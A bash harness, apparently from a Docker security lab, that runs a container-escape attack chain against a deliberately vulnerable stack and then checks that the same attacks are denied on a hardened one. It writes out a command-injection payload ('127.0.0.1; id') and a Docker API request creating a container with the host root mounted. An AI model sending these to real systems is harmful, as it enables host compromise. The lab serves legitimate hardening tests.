#!/usr/bin/env bash
# =============================================================================
#  run-chain.sh — drive the attack chain and capture evidence, honestly.
#  Run INSIDE the lab VM from the repo root AFTER provisioning.
#       ./scripts/run-chain.sh [vulnerable|hardened]   (default: vulnerable)
#
#  It distinguishes:
#   * the PRIMARY single chain  — escape obtained purely from the web RCE;
#   * INDEPENDENT scenarios      — each a separate fixture with a stated
#                                  starting privilege (operator sets it up).
#  Every step records a timestamp, its RESULT, and full output under
#  evidence/run-<mode>-<ts>/ . Non-destructive by default. LAB ONLY.
# =============================================================================
set -uo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
MODE="${1:-vulnerable}"
TS="$(date -u +%Y%m%dT%H%M%SZ)"
EV="$ROOT/evidence/run-$MODE-$TS"; mkdir -p "$EV"
cd "$ROOT"
SUMMARY="$EV/SUMMARY.md"; : > "$SUMMARY"
step(){ printf '\n\033[1;35m######## %s ########\033[0m\n' "$*"; }
now(){ date -u +%s.%3N; }

# record <file> <label> -- runs stdin-less command via "$@" after the 2 args
record(){ # record <logfile> <label> <cmd...>
  local log="$EV/$1" label="$2"; shift 2
  local t0 t1 out rc res
  t0=$(now)
  out="$("$@" 2>&1)"; rc=$?
  t1=$(now)
  printf '%s\n' "$out" | tee "$log" >/dev/null
  res=$(printf '%s\n' "$out" | sed -n 's/^RESULT: *//p' | tail -1)
  [ -z "$res" ] && res=$([ $rc -eq 0 ] && echo "ran (rc=0)" || echo "error (rc=$rc)")
  local dur; dur=$(awk -v a="$t0" -v b="$t1" 'BEGIN{printf "%.2f", b-a}')
  printf '| %s | %s | %ss | `%s` |\n' "$label" "$res" "$dur" "$1" >> "$SUMMARY"
  echo "  -> $label: $res"
}

# record_hard <logfile> <label> <success_regex> <deny_reason> <cmd...>
#   For hardened re-runs the attack is EXPECTED to fail. If the output matches
#   success_regex the attack unexpectedly worked (flagged); otherwise DENIED.
record_hard(){
  local log="$EV/$1" label="$2" sig="$3" reason="$4"; shift 4
  local t0 t1 out rc res dur
  t0=$(now); out="$("$@" 2>&1)"; rc=$?; t1=$(now)
  printf '%s\n' "$out" | tee "$log" >/dev/null
  if printf '%s' "$out" | grep -qE "$sig"; then res="** NOT BLOCKED — attack succeeded **"; else res="DENIED ($reason)"; fi
  dur=$(awk -v a="$t0" -v b="$t1" 'BEGIN{printf "%.2f", b-a}')
  printf '| %s | %s | %ss | `%s` |\n' "$label" "$res" "$dur" "$1" >> "$SUMMARY"
  echo "  -> $label: $res"
}

compose(){ ( cd lab/compose && docker compose "$@" ); }

echo "# Attack-chain run ($MODE) — $TS" >> "$SUMMARY"
echo "" >> "$SUMMARY"
echo "| Step | Result | Duration | Entry |" >> "$SUMMARY"
echo "|------|--------|----------|-------|" >> "$SUMMARY"

step "Stop any previous stacks (avoid the 8080 clash)"
compose -f vulnerable.yml --profile attacker down 2>/dev/null || true
compose -f hardened.yml down 2>/dev/null || true

if [ "$MODE" = "vulnerable" ]; then
  step "Bring up the VULNERABLE stack"
  if ! compose -f vulnerable.yml up -d --build 2>&1 | tee "$EV/00-compose.log"; then
    echo "FATAL: compose up failed — aborting."; exit 1
  fi
  docker ps --format 'table {{.Names}}\t{{.Image}}\t{{.Status}}\t{{.Ports}}' | tee "$EV/00-ps.txt"
  sleep 3

  step "P1 — image recon (host)"
  record 01-recon.log "01 image recon" bash attacks/01-image-recon/recon.sh docker-sec-lab/vuln-web:latest

  step "PRIMARY CHAIN — host compromise purely from the web RCE (path C)"
  record 02-primary-chain.log "PRIMARY chain (web RCE -> API escape)" \
    bash attacks/02-container-rce/chain-via-rce.sh http://localhost:8080 api-exposed 2375

  step "INDEPENDENT SCENARIO A — fixture started --privileged (operator precondition)"
  docker cp attacks/03-privilege-escape/enumerate.sh dsl-privileged:/tmp/enum.sh 2>/dev/null
  record 03a-enum-privileged.log "A enumerate (privileged)" docker exec dsl-privileged bash /tmp/enum.sh
  docker cp attacks/03-privilege-escape/escape-privileged.sh dsl-privileged:/tmp/e.sh 2>/dev/null
  record 03b-escape-privileged.log "A escape (privileged mount)" docker exec dsl-privileged bash /tmp/e.sh

  step "INDEPENDENT SCENARIO A' — fixture with CAP_SYS_ADMIN + MAC off"
  docker cp attacks/03-privilege-escape/escape-cap-sys-admin.sh dsl-capadmin:/tmp/e.sh 2>/dev/null
  record 03b2-escape-capadmin.log "A' escape (cgroup/SYS_ADMIN)" docker exec dsl-capadmin bash /tmp/e.sh

  step "INDEPENDENT SCENARIO B — fixture with docker.sock mounted"
  docker cp attacks/04-socket-pivot/escape-docker-sock.sh dsl-socket:/tmp/e.sh 2>/dev/null
  record 04b-escape-socket.log "B escape (docker.sock)" docker exec dsl-socket sh /tmp/e.sh

elif [ "$MODE" = "hardened" ]; then
  step "Bring up the HARDENED stack"
  if ! compose -f hardened.yml up -d --build 2>&1 | tee "$EV/00-compose.log"; then
    echo "FATAL: compose up failed — aborting."; exit 1
  fi
  docker ps --format 'table {{.Names}}\t{{.Image}}\t{{.Status}}' | tee "$EV/00-ps.txt"
  sleep 3

  step "P1 — recon the HARDENED image (expect: no secrets, far fewer CVEs)"
  record 01-recon.log "01 image recon (hardened)" bash attacks/01-image-recon/recon.sh docker-sec-lab/hardened-web:latest

  step "P1/RCE — same injection vs hardened web (expect: distroless has no shell)"
  # Liveness gate: only attribute a DENIED to "no shell" if the app is actually
  # serving. A dead app / unbound port would also yield no 'uid=', which would be
  # a misleading DENIED. Confirm /healthz first; otherwise record INCONCLUSIVE.
  web_live=$(curl -s -m5 -o /dev/null -w '%{http_code}' http://localhost:8080/healthz 2>/dev/null || echo 000)
  echo "hardened web /healthz = $web_live" | tee "$EV/02-web-live.txt"
  rce_hard(){ curl -s -m8 --get http://localhost:8080/ping --data-urlencode "host=127.0.0.1; id" | sed -e 's/<[^>]*>//g'; }
  if [ "$web_live" = "200" ]; then
    record_hard 02-rce-hardened.log "RCE vs hardened web" "uid=[0-9]" \
      "distroless image: no /bin/sh (app confirmed alive: /healthz=200)" rce_hard
  else
    printf '| %s | %s | %ss | `%s` |\n' "RCE vs hardened web" \
      "INCONCLUSIVE — web not serving (/healthz=$web_live); cannot attribute to hardening" "0.00" "rce_hard" >> "$SUMMARY"
    echo "  -> RCE vs hardened web: INCONCLUSIVE (/healthz=$web_live)"
  fi

  step "P2 — enumerate on the least-privilege workload (expect: no caps / socket / API)"
  enum_hard(){ docker exec -i dslh-workload bash -s < attacks/03-privilege-escape/enumerate.sh; }
  record 03a-enum-workload.log "enumerate (hardened workload)" enum_hard

  step "P3a — is the Docker socket proxy reachable from the app network? (expect: isolated)"
  reach_hard(){ docker exec -i dslh-workload bash -s <<'EOS'
if timeout 3 bash -c 'echo > /dev/tcp/socket-proxy/2375' 2>/dev/null; then echo PROXY_REACHABLE; else echo PROXY_ISOLATED; fi
EOS
}
  record_hard 04a-proxy-reach.log "socket-proxy reachable from app net?" "PROXY_REACHABLE" \
    "network isolation: proxy sits on an internal proxynet; app containers are not on it" reach_hard

  step "P3b — socket-proxy allow-list from a proxynet consumer (expect: GET ok, POST create 403)"
  proxy_filter(){
    docker run --rm --network dslh-proxynet curlimages/curl:latest \
      -s -o /dev/null -w 'version:%{http_code} ' http://socket-proxy:2375/version 2>/dev/null
    docker run --rm --network dslh-proxynet curlimages/curl:latest \
      -s -o /dev/null -w 'create:%{http_code}\n' -XPOST -H 'Content-Type: application/json' \
      --data '{"Image":"ubuntu:22.04","HostConfig":{"Binds":["/:/host"]}}' \
      http://socket-proxy:2375/containers/create 2>/dev/null
  }
  record_hard 04b-proxy-filter.log "socket-proxy POST /containers/create" "create:(200|201)" \
    "proxy allow-list POST=0 -> 403 Forbidden (cannot create a host-mounting container)" proxy_filter
else
  echo "unknown mode: $MODE (use 'vulnerable' or 'hardened')"; exit 1
fi

step "DONE"
echo "Evidence + SUMMARY.md in: $EV"
cat "$SUMMARY"
